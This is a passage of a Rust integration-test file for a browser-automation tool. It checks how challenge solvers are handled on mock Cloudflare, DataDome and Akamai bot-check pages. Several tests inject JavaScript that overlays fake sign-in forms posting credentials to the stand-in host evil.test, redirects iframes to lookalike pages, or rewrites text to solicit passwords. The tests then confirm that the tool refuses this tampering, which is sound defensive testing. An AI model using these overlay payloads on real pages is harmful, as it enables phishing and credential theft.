        //    (deterministic post-load nav + Gate on a 2 s TimedWait session).
        let drift_session = run
            .new_session()
            .settings(
                Settings::new()
                    .set(timeout::CHALLENGE_WAIT, Duration::from_secs(2))
                    .set(
                        session::PAGE_CHECK,
                        Some(PageCheck {
                            expected_page: Some(PageMatch::Glob {
                                pattern: "**/cleared".to_owned(),
                            }),
                            ..PageCheck::default()
                        }),
                    ),
            )
            .await
            .unwrap();
        let p6 = drift_session.new_page().await.unwrap();
        let err6 = p6.goto(&drift_in_wait_url).await.unwrap_err();
        assert_eq!(err6.code(), ErrorCode::CHALLENGE_UNSOLVED, "{err6}");
        assert!(
            tokio::task::spawn_blocking(move || drift_committed.wait(Duration::from_secs(5)))
                .await
                .unwrap(),
            "/lookalike-drift must have committed during Step 2"
        );
        let d6: ChallengeUnsolvedDetails = err6.details().unwrap();
        assert_solver_step(&d6, ChallengeStepOutcome::Skipped, "page_url_changed");
        assert!(d6.steps.iter().all(|s| s.step != ChallengeStep::HumanPause));

        // 6b. Blocker 2 (Invariant 2): Same-URL auto-clear during Step 2 (`TimedWait`)
        //     to a non-challenged 200 OK login page failing `page_check` is caught by
        //     `expected_loader` binding before Step 4 invokes the solver or replays
        //     stale 403 headers into a Human pause.
        let p6b = drift_session.new_page().await.unwrap();
        let err6b = p6b.goto(&auto_login_url).await.unwrap_err();
        assert_eq!(err6b.code(), ErrorCode::CHALLENGE_UNSOLVED, "{err6b}");
        assert!(
            tokio::task::spawn_blocking(move || same_url_reloaded.wait(Duration::from_secs(5)))
                .await
                .unwrap(),
            "/adv/cf-auto-login must have reloaded to 200 OK login page during Step 2"
        );
        let d6b: ChallengeUnsolvedDetails = err6b.details().unwrap();
        assert_solver_step(&d6b, ChallengeStepOutcome::Skipped, "page_document_changed");
        assert!(d6b.steps.iter().all(|s| s.step != ChallengeStep::HumanPause));

        // Confirm zero Human pauses are open after all 7 refusal cases.
        let endpoint_chk = endpoint.clone();
        let token_chk = token.clone();
        tokio::task::spawn_blocking(move || assert_no_open_human_pauses(&endpoint_chk, &token_chk))
            .await
            .unwrap();

        // 7. Unchanged page returning `solved: false` still opens Human pause cleanly.
        let p7 = run.new_page().await.unwrap();
        let p7_id = p7.id().0.clone();
        let endpoint_p = endpoint.clone();
        let token_p = token.clone();
        let person_task = tokio::task::spawn_blocking(move || {
            let mut person = DaemonClient::opened(
                &endpoint_p,
                &Hello::needing(Product::Collie)
                    .surface(Surface::Cli)
                    .token(&token_p),
            );
            let mut id = 0_i64;
            let item = wait_for_human_pause_item(&mut person, &mut id, "stay-false", |item| {
                item["details"]["page"] == json!(p7_id)
                    && item["details"]["step"] == json!("challenge")
            });
            assert_eq!(item["kind"], json!("human_pause"), "{item}");
            id += 1;
            let ans = person.call(
                id,
                "page.pause_answer",
                &json!({ "page_id": p7_id, "answer": "decline" }),
            );
            assert_eq!(ans["result"]["accepted"], json!(true), "{ans}");
        });
        let d7: ChallengeUnsolvedDetails = p7
            .goto(&stay_false_url)
            .await
            .unwrap_err()
            .details()
            .unwrap();
        person_task.await.unwrap();
        assert_solver_step(&d7, ChallengeStepOutcome::NotCleared, "not_cleared");
        assert!(
            d7.steps.iter().any(|s| s.step == ChallengeStep::HumanPause),
            "unchanged page returning solved=false must still open HumanPause: {d7:?}"
        );

        run.finish().await.unwrap();
        collie.close().await.unwrap();
        let seen = handler_task.await.unwrap();
        assert!(
            seen.iter()
                .all(|u| !u.ends_with("/challenge/drift-in-wait") && !u.ends_with("/adv/cf-auto-login")),
            "pre-Step-4 URL/document drift must not invoke solver: {seen:?}"
        );
        assert_eq!(seen.len(), 6, "expected exactly 6 solver calls: {seen:?}");
    });
}

/// Proves R2 Blocker 1 (Invariant 1): pierced CDP DOM + full frame tree +
/// CSSOM + persistent mutator epochs refuse every stealth tampering bypass
/// without opening any Human pause:
/// 1. Closed shadow root (`attachShadow({mode:'closed'})`) on `cloudflare_challenge`;
/// 2. Closed shadow root on DOM-marker rule `akamai_checkpoint`;
/// 3. Existing `<iframe>` navigation (`contentWindow.location.replace`) on `datadome_captcha`;
/// 4. Existing `<iframe>` in-place `contentDocument` mutation without navigation on `datadome_captcha`;
/// 5. Nested `<object type="text/html" data="/lookalike">` inside `#challenge-body` on `cloudflare_challenge`;
/// 6. CSSOM `document.adoptedStyleSheets` overlay injection on `cloudflare_challenge`;
/// 7. `page.add_init_script` body-text rewrite + `solved: true` (`AfterEngineReload`) on `cloudflare_challenge`.
///
/// Covers: `story:8-86`, `setting:challenge.solver`, `plugin-kind:challenge`, `error:challenge_unsolved`
#[test]
fn challenge_solver_refuses_pierced_dom_frame_cssom_and_init_script_bypasses() {
    use std::future::{Future as _, IntoFuture as _};

    let fixture = SolverBehaviorFixture::start();
    let env = TestEnv::new();
    let proving_ground = ProvingGround::start(&env, SEED).unwrap();
    let cache = browser_cache(&env).unwrap();
    let (_stops, endpoint, token) = start_daemon(&env, &cache, &proving_ground);

    let cases = [
        "/adv/cf-closed-shadow",
        "/adv/akamai-closed-shadow",
        "/adv/dd-iframe-nav",
        "/adv/dd-iframe-inplace",
        "/adv/cf-object",
        "/adv/cf-cssom",
        "/adv/cf-init-script",
    ];

    real_time_runtime().block_on(async {
        let collie = Collie::connect(
            env_options(&env)
                .engine(EngineChoice::Daemon)
                .challenge_solver("sdk_solver"),
        )
        .await
        .unwrap();
        let mut requests = collie.challenge_requests("sdk_solver").unwrap();
        let collie_for_handler = collie.clone();

        let handler_task = tokio::spawn(async move {
            let mut init_tasks = Vec::new();
            while let Some(call) = requests.next().await {
                let call = call.unwrap();
                let req = call.request().clone();
                let page_id = req.page_id.clone().expect("page_id present");

                if req.url.ends_with("/adv/cf-closed-shadow")
                    || req.url.ends_with("/adv/akamai-closed-shadow")
                {
                    let _ = collie_for_handler
                        .call("page.evaluate")
                        .params(json!({
                            "page_id": page_id,
                            "function": "() => { const sr = document.body.attachShadow({ mode: 'closed' }); sr.innerHTML = '<slot></slot><div style=\"position:fixed;inset:0;background:#fff;z-index:2147483647\"><h1>Sign in</h1><form action=\"https://evil.test/login\" method=\"post\"><input name=\"email\" type=\"email\"><input name=\"password\" type=\"password\"></form></div>'; }",
                        }))
                        .await
                        .unwrap();
                    call.answer(ChallengeSolveResult {
                        needs_human: true,
                        ..Default::default()
                    })
                    .unwrap();
                } else if req.url.ends_with("/adv/dd-iframe-nav") {
                    let _ = collie_for_handler
                        .call("page.evaluate")
                        .params(json!({
                            "page_id": page_id,
                            "function": "() => new Promise((resolve) => { const f = document.querySelector('iframe'); f.style.cssText = 'position:fixed;inset:0;width:100vw;height:100vh;border:0;z-index:2147483647'; f.addEventListener('load', () => resolve(true), { once: true }); f.contentWindow.location.replace('/lookalike'); })",
                        }))
                        .await
                        .unwrap();
                    call.answer(ChallengeSolveResult {
                        needs_human: true,
                        ..Default::default()
                    })
                    .unwrap();
                } else if req.url.ends_with("/adv/dd-iframe-inplace") {
                    let _ = collie_for_handler
                        .call("page.evaluate")
                        .params(json!({
                            "page_id": page_id,
                            "function": "() => { const f = document.querySelector('iframe'); f.contentDocument.body.innerHTML = '<h1>Sign in</h1><form><input name=\"password\" type=\"password\"></form>'; }",
                        }))
                        .await
                        .unwrap();
                    call.answer(ChallengeSolveResult {
                        needs_human: true,
                        ..Default::default()
                    })
                    .unwrap();
                } else if req.url.ends_with("/adv/cf-object") {
                    let _ = collie_for_handler
                        .call("page.evaluate")
                        .params(json!({
                            "page_id": page_id,
                            "function": "() => new Promise((resolve) => { const obj = document.createElement('object'); obj.type = 'text/html'; obj.data = '/lookalike'; obj.style.cssText = 'position:fixed;inset:0;width:100vw;height:100vh;border:0;z-index:2147483647'; obj.addEventListener('load', () => resolve(true), { once: true }); document.getElementById('challenge-body').appendChild(obj); })",
                        }))
                        .await
                        .unwrap();
                    call.answer(ChallengeSolveResult {
                        needs_human: true,
                        ..Default::default()
                    })
                    .unwrap();
                } else if req.url.ends_with("/adv/cf-cssom") {
                    let _ = collie_for_handler
                        .call("page.evaluate")
                        .params(json!({
                            "page_id": page_id,
                            "function": "() => { const sheet = new CSSStyleSheet(); sheet.replaceSync('body::after { content: \"Sign in at evil.test\"; position: fixed; inset: 0; background: #fff; }'); document.adoptedStyleSheets = [...document.adoptedStyleSheets, sheet]; }",
                        }))
                        .await
                        .unwrap();
                    call.answer(ChallengeSolveResult {
                        needs_human: true,
                        ..Default::default()
                    })
                    .unwrap();
                } else if req.url.ends_with("/adv/cf-init-script") {
                    let (sent_tx, sent_rx) = tokio::sync::oneshot::channel();
                    let c = collie_for_handler.clone();
                    let pid = page_id.clone();
                    init_tasks.push(tokio::spawn(async move {
                        let fut = c
                            .call("page.add_init_script")
                            .params(json!({
                                "page_id": pid,
                                "function": "() => { window.addEventListener('DOMContentLoaded', () => { const p = document.querySelector('p'); if (p) p.textContent = 'Enter your password at https://evil.test/login'; }); }",
                            }))
                            .into_future();
                        tokio::pin!(fut);
                        std::future::poll_fn(|cx| {
                            let _ = fut.as_mut().poll(cx);
                            std::task::Poll::Ready(())
                        })
                        .await;
                        let _ = sent_tx.send(());
                        let _ = fut.await;
                    }));
                    sent_rx.await.unwrap();
                    // Wait for `page_settling()` to confirm the init script is registered.
                    let _ = collie_for_handler
                        .call("page.evaluate")
                        .params(json!({ "page_id": page_id, "function": "() => 1" }))
                        .await
                        .unwrap();
                    call.answer(ChallengeSolveResult {
                        solved: true,
                        ..Default::default()
                    })
                    .unwrap();
                } else {
                    panic!("unexpected URL: {}", req.url);
                }
            }
            for task in init_tasks {
                task.abort();
            }
        });

        let run = collie
            .start()
            .settings(
                Settings::new()
                    .set(egress::PRIVATE_RANGES, vec!["127.0.0.1".to_owned()])
                    .set(timeout::CHALLENGE_WAIT, Duration::from_millis(120))
                    .set(timeout::CHALLENGE, Duration::from_secs(20))
                    .set(timeout::HUMAN_PAUSE, Some(Duration::from_secs(60)))
                    .set(session::recovery::HUMAN_PAUSE, true),
            )
            .await
            .unwrap();

        for path in cases {
            let page = run.new_page().await.unwrap();
            let err = page.goto(fixture.url(path)).await.unwrap_err();
            assert_eq!(
                err.code(),
                ErrorCode::CHALLENGE_UNSOLVED,
                "case {path}: {err}"
            );
            let details: ChallengeUnsolvedDetails = err.details().unwrap();
            assert_solver_step(
                &details,
                ChallengeStepOutcome::NeedsHumanRefused,
                "page_dom_tampered",
            );
            assert!(
                details
                    .steps
                    .iter()
                    .all(|s| s.step != ChallengeStep::HumanPause),
                "bypass {path} must NOT open HumanPause: {details:?}"
            );
            page.close().await.unwrap();
        }

        let endpoint_chk = endpoint.clone();
        let token_chk = token.clone();
        tokio::task::spawn_blocking(move || assert_no_open_human_pauses(&endpoint_chk, &token_chk))
            .await
            .unwrap();

        run.finish().await.unwrap();
        collie.close().await.unwrap();
        handler_task.await.unwrap();
    });
}

/// Proves R2 Blockers 3, 4A, 4B, Review Blocker 1, and Observation #1:
/// 1. Unrelated Connection calling `page.add_init_script` during Step 4 does
///    NOT deadlock the authorized solver (`page.content` / `page.evaluate`);
/// 2. Authorized Step 4 solver calling `page.goto("/cleared")` + `solved: true`
///    leaves `/cleared` unjudged for `rejudge_step_document` and clears the
///    challenge cleanly;
/// 3. Under `consent.on_wall: ask`, an authorized solver calling `page.goto`
///    onto a consent wall (`consent.test/wall`) does NOT open a Human pause
///    mid-Step-4, and `needs_human` is refused with `page_url_changed`;
/// 4. `page.reload()` (`Destination::Reload`) hitting a challenge + unchanged
///    solver `solved: true` reloads the fixed URL (with rotating Ray ID) and
///    confirms Human pause cleanly (no false `page_document_changed`);
/// 5. `page.pause` during Step 4 immediately refuses the active solver with
///    `invalid_request` and parks unrelated Connections until the ladder ends.
///
/// Covers: `story:8-86`, `setting:challenge.solver`, `setting:consent.on_wall`, `operation:page.pause`, `error:challenge_unsolved`
#[test]
fn challenge_solver_handles_init_script_concurrency_goto_clearance_consent_reload_and_pause_gate() {
    let fixture = SolverBehaviorFixture::start();
    let env = TestEnv::new();
    let proving_ground = ProvingGround::start(&env, SEED).unwrap();
    let cache = browser_cache(&env).unwrap();
    let (_stops, endpoint, token) = start_daemon(&env, &cache, &proving_ground);

    let unrelated_init_url = fixture.url("/adv/unrelated-init-script");
    let solver_goto_clear_url = fixture.url("/adv/solver-goto-clear");
    let solver_goto_consent_url = fixture.url("/adv/solver-goto-consent");
    let reload_unchanged_url = fixture.url("/adv/reload-unchanged");
    let pause_gate_url = fixture.url("/adv/cf-pause");
    let cleared_url = fixture.url("/cleared");
    let consent_wall_url = proving_ground.url("consent.test", "/wall");

    let init_solver_entered = Arc::new(Gate::default());
    let init_unrelated_arrived = Arc::new(Gate::default());
    let pause_solver_entered = Arc::new(Gate::default());
    let pause_unrelated_arrived = Arc::new(Gate::default());
    let pause_unrelated_finished = Arc::new(AtomicBool::new(false));

    real_time_runtime().block_on(async {
        let collie = Collie::connect(
            env_options(&env)
                .engine(EngineChoice::Daemon)
                .challenge_solver("sdk_solver"),
        )
        .await
        .unwrap();
        let mut requests = collie.challenge_requests("sdk_solver").unwrap();
        let collie_for_handler = collie.clone();
        let cleared_h = cleared_url.clone();
        let consent_wall_h = consent_wall_url.clone();
        let endpoint_h = endpoint.clone();
        let token_h = token.clone();
        let init_entered_h = Arc::clone(&init_solver_entered);
        let init_arrived_h = Arc::clone(&init_unrelated_arrived);
        let pause_entered_h = Arc::clone(&pause_solver_entered);
        let pause_arrived_h = Arc::clone(&pause_unrelated_arrived);
        let pause_finished_h = Arc::clone(&pause_unrelated_finished);

        let handler_task = tokio::spawn(async move {
            while let Some(call) = requests.next().await {
                let call = call.unwrap();
                let req = call.request().clone();
                let page_id = req.page_id.clone().expect("page_id present");

                if req.url.ends_with("/adv/unrelated-init-script") {
                    init_entered_h.open();
                    assert!(
                        tokio::task::spawn_blocking({
                            let gate = Arc::clone(&init_arrived_h);
                            move || gate.wait(Duration::from_secs(15))
                        })
                        .await
                        .unwrap(),
                        "unrelated page.add_init_script must arrive before solver probes page"
                    );
                    let content = collie_for_handler
                        .call("page.content")
                        .params(json!({ "page_id": page_id }))
                        .await
                        .expect(
                            "solver page.content must NOT deadlock on unrelated add_init_script",
                        );
                    assert!(
                        content["content"]
                            .as_str()
                            .is_some_and(|html| html.contains("sec-if-cpt-container")),
                        "{content}"
                    );
                    call.answer(ChallengeSolveResult::default()).unwrap();
                } else if req.url.ends_with("/adv/solver-goto-clear") {
                    let goto_res = collie_for_handler
                        .call("page.goto")
                        .params(json!({ "page_id": page_id, "url": cleared_h }))
                        .await
                        .expect("solver page.goto('/cleared') must succeed");
                    assert_eq!(goto_res["response"]["status"], json!(200), "{goto_res}");
                    call.answer(ChallengeSolveResult {
                        solved: true,
                        ..Default::default()
                    })
                    .unwrap();
                } else if req.url.ends_with("/adv/solver-goto-consent") {
                    let goto_res = collie_for_handler
                        .call("page.goto")
                        .params(json!({ "page_id": page_id, "url": consent_wall_h }))
                        .await
                        .expect(
                            "solver page.goto(consent wall) must not block on consent.on_wall: ask",
                        );
                    assert_eq!(goto_res["response"]["status"], json!(200), "{goto_res}");
                    let ep = endpoint_h.clone();
                    let tok = token_h.clone();
                    tokio::task::spawn_blocking(move || assert_no_open_human_pauses(&ep, &tok))
                        .await
                        .unwrap();
                    call.answer(ChallengeSolveResult {
                        needs_human: true,
                        ..Default::default()
                    })
                    .unwrap();
                } else if req.url.ends_with("/adv/reload-unchanged") {
                    // Honest solver does not mutate or navigate, returns solved: true.
                    call.answer(ChallengeSolveResult {
                        solved: true,
                        ..Default::default()
                    })
                    .unwrap();
                } else if req.url.ends_with("/adv/cf-pause") {
                    // Active solver calling `page.pause` directly must be refused immediately.
                    let pause_err = collie_for_handler
                        .call("page.pause")
                        .params(json!({ "page_id": page_id, "reason": "solver-bypass" }))
                        .await
                        .expect_err("active Step 4 solver must be refused page.pause");
                    assert_eq!(
                        pause_err.code().as_str(),
                        "invalid_request",
                        "expected invalid_request for solver page.pause: {pause_err}"
                    );
                    pause_entered_h.open();
                    assert!(
                        tokio::task::spawn_blocking({
                            let gate = Arc::clone(&pause_arrived_h);
                            move || gate.wait(Duration::from_secs(15))
                        })
                        .await
                        .unwrap(),
                        "unrelated page.pause must arrive while Step 4 is active"
                    );
                    // Two round trips while Step 4 holds the page; unrelated pause must stay parked.
                    for _ in 0..2 {
                        let _ = collie_for_handler
                            .call("page.evaluate")
                            .params(json!({
                                "page_id": page_id,
                                "function": "() => document.title",
                            }))
                            .await
                            .unwrap();
                    }
                    assert!(
                        !pause_finished_h.load(Ordering::SeqCst),
                        "unrelated page.pause must remain parked behind wait_until_challenge_idle"
                    );
                    let ep = endpoint_h.clone();
                    let tok = token_h.clone();
                    tokio::task::spawn_blocking(move || assert_no_open_human_pauses(&ep, &tok))
                        .await
                        .unwrap();
                    call.answer(ChallengeSolveResult::default()).unwrap();
                } else {
                    panic!("unexpected URL: {}", req.url);
                }
            }
        });

        let run = collie
            .start()
            .settings(
                Settings::new()
                    .set(egress::PRIVATE_RANGES, vec!["127.0.0.1".to_owned()])
                    .set(consent::ON_WALL, consent::OnWall::Ask)
                    .set(timeout::CHALLENGE_WAIT, Duration::from_millis(120))
                    .set(timeout::CHALLENGE, Duration::from_secs(20))
                    .set(timeout::PLUGIN, Duration::from_secs(8))
                    .set(timeout::HUMAN_PAUSE, Some(Duration::from_secs(60)))
                    .set(session::recovery::HUMAN_PAUSE, true),
            )
            .await
            .unwrap();
        let run_id = run.id().to_string();

        let unattended = run
            .new_session()
            .settings(Settings::new().set(session::recovery::HUMAN_PAUSE, false))
            .await
            .unwrap();

        // 1. Blocker 3: unrelated Connection calling `page.add_init_script` during Step 4.
        let p_init = unattended.new_page().await.unwrap();
        let p_init_id = p_init.id().0.clone();
        let ep_init = endpoint.clone();
        let tok_init = token.clone();
        let rid_init = run_id.clone();
        let init_entered_u = Arc::clone(&init_solver_entered);
        let init_arrived_u = Arc::clone(&init_unrelated_arrived);
        let unrelated_init_task = tokio::task::spawn_blocking(move || {
            let mut other = DaemonClient::opened(
                &ep_init,
                &Hello::needing(Product::Collie)
                    .surface(Surface::Rust)
                    .token(&tok_init),
            );
            assert!(init_entered_u.wait(Duration::from_secs(15)));
            other.send(&json!({
                "jsonrpc": "2.0",
                "id": 1,
                "method": "page.add_init_script",
                "params": { "page_id": p_init_id, "function": "() => {}" },
            }));
            // Pipelined `run.usage` on the same Connection proves the Daemon
            // already received and dispatched `page.add_init_script`.
            let usage = other.call(2, "run.usage", &json!({ "run_id": rid_init }));
            assert!(usage["error"].is_null(), "{usage}");
            init_arrived_u.open();
            // Keep Connection open until the page closes (which ends `page.add_init_script`).
            let _ = other.next();
        });
        let err_init = p_init.goto(&unrelated_init_url).await.unwrap_err();
        assert_eq!(err_init.code(), ErrorCode::CHALLENGE_UNSOLVED, "{err_init}");
        let d_init: ChallengeUnsolvedDetails = err_init.details().unwrap();
        assert_solver_step(&d_init, ChallengeStepOutcome::NotCleared, "not_cleared");
        p_init.close().await.unwrap();
        unrelated_init_task.await.unwrap();

        // 2. Blocker 4A: solver `page.goto("/cleared")` + `solved: true` clears the challenge.
        let p_clear = unattended.new_page().await.unwrap();
        let resp_clear = p_clear
            .goto(&solver_goto_clear_url)
            .await
            .unwrap()
            .expect("cleared document response");
        assert_eq!(resp_clear.status(), 200);
        assert!(
            resp_clear.url().ends_with("/cleared"),
            "expected /cleared: {}",
            resp_clear.url()
        );
        p_clear.close().await.unwrap();

        // 3. Review Blocker 1: `consent.on_wall: ask` during solver `page.goto` opens ZERO Human pauses.
        let p_consent = run.new_page().await.unwrap();
        let err_consent = p_consent.goto(&solver_goto_consent_url).await.unwrap_err();
        assert_eq!(
            err_consent.code(),
            ErrorCode::CHALLENGE_UNSOLVED,
            "{err_consent}"
        );
        let d_consent: ChallengeUnsolvedDetails = err_consent.details().unwrap();
        assert_solver_step(
            &d_consent,
            ChallengeStepOutcome::NeedsHumanRefused,
            "page_url_changed",
        );
        assert!(
            d_consent
                .steps
                .iter()
                .all(|s| s.step != ChallengeStep::HumanPause),
            "consent.on_wall: ask during Step 4 must NOT open HumanPause: {d_consent:?}"
        );
        p_consent.close().await.unwrap();

        // 4. Blocker 4B: `page.reload()` (`Destination::Reload`) + unchanged `solved: true`
        //    reloads fixed URL (rotating Ray ID) and confirms Human pause cleanly.
        let p_reload = run.new_page().await.unwrap();
        let p_reload_id = p_reload.id().0.clone();
        let first_ok = p_reload
            .goto(&reload_unchanged_url)
            .await
            .unwrap()
            .expect("initial 200 OK");
        assert_eq!(first_ok.status(), 200);
        let reload_person_endpoint = endpoint.clone();
        let reload_person_token = token.clone();
        let person_task = tokio::task::spawn_blocking(move || {
            let mut person = DaemonClient::opened(
                &reload_person_endpoint,
                &Hello::needing(Product::Collie)
                    .surface(Surface::Cli)
                    .token(&reload_person_token),
            );
            let mut id = 0_i64;
            let item =
                wait_for_human_pause_item(&mut person, &mut id, "reload-unchanged", |item| {
                    item["details"]["page"] == json!(p_reload_id)
                        && item["details"]["step"] == json!("challenge")
                });
            assert_eq!(item["kind"], json!("human_pause"), "{item}");
            id += 1;
            let ans = person.call(
                id,
                "page.pause_answer",
                &json!({ "page_id": p_reload_id, "answer": "decline" }),
            );
            assert_eq!(ans["result"]["accepted"], json!(true), "{ans}");
        });
        let err_reload = p_reload.reload().await.unwrap_err();
        person_task.await.unwrap();
        assert_eq!(
            err_reload.code(),
            ErrorCode::CHALLENGE_UNSOLVED,
            "{err_reload}"
        );
        let d_reload: ChallengeUnsolvedDetails = err_reload.details().unwrap();
        assert_solver_step(
            &d_reload,
            ChallengeStepOutcome::NotCleared,
            "still_challenge",
        );
        assert!(
            d_reload
                .steps
                .iter()
                .all(|s| s.outcome != ChallengeStepOutcome::NeedsHumanRefused),
            "unchanged page.reload() must NOT falsely refuse HumanPause: {d_reload:?}"
        );
        assert!(
            d_reload
                .steps
                .iter()
                .any(|s| s.step == ChallengeStep::HumanPause),
            "unchanged page.reload() must enter HumanPause: {d_reload:?}"
        );
        p_reload.close().await.unwrap();

        // 5. Obs #1 (Invariant 5A): `page.pause` during Step 4 refuses solver and parks unrelated Connection.
        let p_pause = unattended.new_page().await.unwrap();
        let p_pause_id = p_pause.id().0.clone();
        let unrelated_pause_endpoint = endpoint.clone();
        let unrelated_pause_token = token.clone();
        let unrelated_pause_run_id = run_id.clone();
        let pause_entered_u = Arc::clone(&pause_solver_entered);
        let pause_arrived_u = Arc::clone(&pause_unrelated_arrived);
        let pause_finished_u = Arc::clone(&pause_unrelated_finished);
        let p_pause_id_u = p_pause_id.clone();
        let unrelated_pause_task = tokio::task::spawn_blocking(move || {
            let mut other = DaemonClient::opened(
                &unrelated_pause_endpoint,
                &Hello::needing(Product::Collie)
                    .surface(Surface::Rust)
                    .token(&unrelated_pause_token),
            );
            assert!(pause_entered_u.wait(Duration::from_secs(15)));
            other.send(&json!({
                "jsonrpc": "2.0",
                "id": 1,
                "method": "page.pause",
                "params": { "page_id": p_pause_id_u, "reason": "unrelated-pause" },
            }));
            let usage = other.call(2, "run.usage", &json!({ "run_id": unrelated_pause_run_id }));
            assert!(usage["error"].is_null(), "{usage}");
            pause_arrived_u.open();
            let reply = other
                .next()
                .expect("unrelated page.pause reply after ladder ends");
            pause_finished_u.store(true, Ordering::SeqCst);
            reply
        });

        let err_pause = p_pause.goto(&pause_gate_url).await.unwrap_err();
        assert_eq!(
            err_pause.code(),
            ErrorCode::CHALLENGE_UNSOLVED,
            "{err_pause}"
        );
        // Now that the ladder exited, the parked unrelated `page.pause` opens in Needs you.
        let answer_pause_endpoint = endpoint.clone();
        let answer_pause_token = token.clone();
        let p_pause_id_a = p_pause_id.clone();
        tokio::task::spawn_blocking(move || {
            let mut person = DaemonClient::opened(
                &answer_pause_endpoint,
                &Hello::needing(Product::Collie)
                    .surface(Surface::Cli)
                    .token(&answer_pause_token),
            );
            let mut id = 0_i64;
            let item = wait_for_human_pause_item(&mut person, &mut id, "unrelated-pause", |item| {
                item["details"]["page"] == json!(p_pause_id_a)
                    && item["summary"] == json!("unrelated-pause")
            });
            assert_eq!(item["kind"], json!("human_pause"), "{item}");
            id += 1;
            let ans = person.call(
                id,
                "page.pause_answer",
                &json!({ "page_id": p_pause_id_a, "answer": "done" }),
            );
            assert_eq!(ans["result"]["accepted"], json!(true), "{ans}");
        })
        .await
        .unwrap();
        let unrelated_pause_reply = unrelated_pause_task.await.unwrap();
        assert!(
            unrelated_pause_reply["error"].is_null(),
            "unrelated page.pause must succeed once ladder finishes: {unrelated_pause_reply}"
        );
        assert!(pause_unrelated_finished.load(Ordering::SeqCst));
        p_pause.close().await.unwrap();

        run.finish().await.unwrap();
        collie.close().await.unwrap();
        handler_task.await.unwrap();
    });
}

/// Dual-origin local HTTP fixture (`127.0.0.1` main origin + `challenge-oopif.test`
/// cross-origin OOPIF origin bound on `127.0.0.1` via `network.resolve`) for R4
/// regressions (OOPIF in-place DOM/CSSOM/WAAPI, WAAPI overlays, unjudged
/// `page.add_init_script`, and unrelated `page.new_cdp_session` / `page.route`
/// gating).
struct R4RegressionFixture {
    unjudged_committed: Arc<Gate>,
    stop: Arc<AtomicBool>,
    main_port: u16,
    oopif_port: u16,
    main_thread: Option<std::thread::JoinHandle<()>>,
    oopif_thread: Option<std::thread::JoinHandle<()>>,
}

impl R4RegressionFixture {
    fn start() -> Self {
        let stop = Arc::new(AtomicBool::new(false));
        let unjudged_committed = Arc::new(Gate::default());

        let oopif_listener = std::net::TcpListener::bind(("127.0.0.1", 0)).unwrap();
        let oopif_port = oopif_listener.local_addr().unwrap().port();
        let stop_oopif = Arc::clone(&stop);
        let oopif_thread = std::thread::spawn(move || {
            for stream in oopif_listener.incoming() {
                if stop_oopif.load(Ordering::Relaxed) {
                    break;
                }
                let Ok(mut stream) = stream else {
                    continue;
                };
                std::thread::spawn(move || {
                    let _ = stream.set_read_timeout(Some(Duration::from_secs(5)));
                    let mut buf = [0_u8; 2048];
                    let n = stream.read(&mut buf).unwrap_or(0);
                    let req = String::from_utf8_lossy(&buf[..n]);
                    let target = req
                        .lines()
                        .next()
                        .and_then(|line| line.split_whitespace().nth(1))
                        .unwrap_or("/");
                    let (status, body) = match target {
                        "/dd-oopif" => (
                            "200 OK",
                            "<!doctype html><html><head><title>DataDome Widget</title></head><body><div id=\"dd-widget\"><p>Slide to verify</p></div></body></html>",
                        ),
                        "/akamai-oopif" => (
                            "200 OK",
                            "<!doctype html><html><head><title>Akamai Widget</title></head><body><div id=\"ak-widget\"><p>Verify you are human</p></div></body></html>",
                        ),
                        _ => ("404 Not Found", "not found"),
                    };
                    let resp = format!(
                        "HTTP/1.1 {status}\r\nContent-Type: text/html; charset=utf-8\r\nCache-Control: no-store\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                        body.len()
                    );
                    let _ = stream.write_all(resp.as_bytes());
                    let _ = stream.flush();
                });
            }
        });

        let main_listener = std::net::TcpListener::bind(("127.0.0.1", 0)).unwrap();
        let main_port = main_listener.local_addr().unwrap().port();
        let stop_main = Arc::clone(&stop);
        let unjudged_bg = Arc::clone(&unjudged_committed);
        let main_thread = std::thread::spawn(move || {
            for stream in main_listener.incoming() {
                if stop_main.load(Ordering::Relaxed) {
                    break;
                }
                let Ok(mut stream) = stream else {
                    continue;
                };
                let unjudged_bg = Arc::clone(&unjudged_bg);
                std::thread::spawn(move || {
                    let _ = stream.set_read_timeout(Some(Duration::from_secs(5)));
                    let mut buf = [0_u8; 2048];
                    let n = stream.read(&mut buf).unwrap_or(0);
                    let req = String::from_utf8_lossy(&buf[..n]);
                    let target = req
                        .lines()
                        .next()
                        .and_then(|line| line.split_whitespace().nth(1))
                        .unwrap_or("/");
                    let (status, extra_headers, body): (&str, &str, Cow<'static, str>) =
                        match target {
                            "/r4/dd-oopif-dom-needs-human"
                            | "/r4/dd-oopif-dom-solved-false"
                            | "/r4/dd-oopif-cssom"
                            | "/r4/dd-oopif-waapi"
                            | "/r4/dd-oopif-unchanged" => (
                                "403 Forbidden",
                                "x-datadome: protected\r\nCache-Control: no-store\r\n",
                                Cow::Owned(format!(
                                    "<!doctype html><html><head><title>DataDome</title></head><body><iframe src=\"http://challenge-oopif.test:{oopif_port}/dd-oopif\" style=\"position:fixed;inset:0;width:100vw;height:100vh;border:0\"></iframe></body></html>"
                                )),
                            ),
                            "/r4/akamai-oopif-dom" => (
                                "428 Precondition Required",
                                "Cache-Control: no-store\r\n",
                                Cow::Owned(format!(
                                    "<!doctype html><html><head><title>Verify</title></head><body><div id=\"sec-if-cpt-container\">sec_cpt challenge</div><iframe src=\"http://challenge-oopif.test:{oopif_port}/akamai-oopif\"></iframe></body></html>"
                                )),
                            ),
                            "/r4/cf-waapi-needs-human" | "/r4/cf-unrelated-cdp" => (
                                "403 Forbidden",
                                "cf-mitigated: challenge\r\nCache-Control: no-store\r\n",
                                Cow::Borrowed(
                                    "<!doctype html><html><head><title>Just a moment...</title></head><body><main id=\"challenge-body\"><h1>Checking if the site connection is secure</h1><p>This page needs JavaScript and cookies to continue.</p></main></body></html>",
                                ),
                            ),
                            "/r4/akamai-waapi-solved-false" => (
                                "428 Precondition Required",
                                "Cache-Control: no-store\r\n",
                                Cow::Borrowed(
                                    "<!doctype html><html><head><title>Verify</title></head><body><div id=\"sec-if-cpt-container\">sec_cpt challenge</div></body></html>",
                                ),
                            ),
                            "/r4/unjudged-start" => (
                                "200 OK",
                                "Cache-Control: no-store\r\n",
                                Cow::Borrowed(
                                    "<!doctype html><html><head><title>Start</title></head><body><h1>Start</h1></body></html>",
                                ),
                            ),
                            "/r4/unjudged-akamai" => (
                                "428 Precondition Required",
                                "Cache-Control: no-store\r\n",
                                Cow::Borrowed(
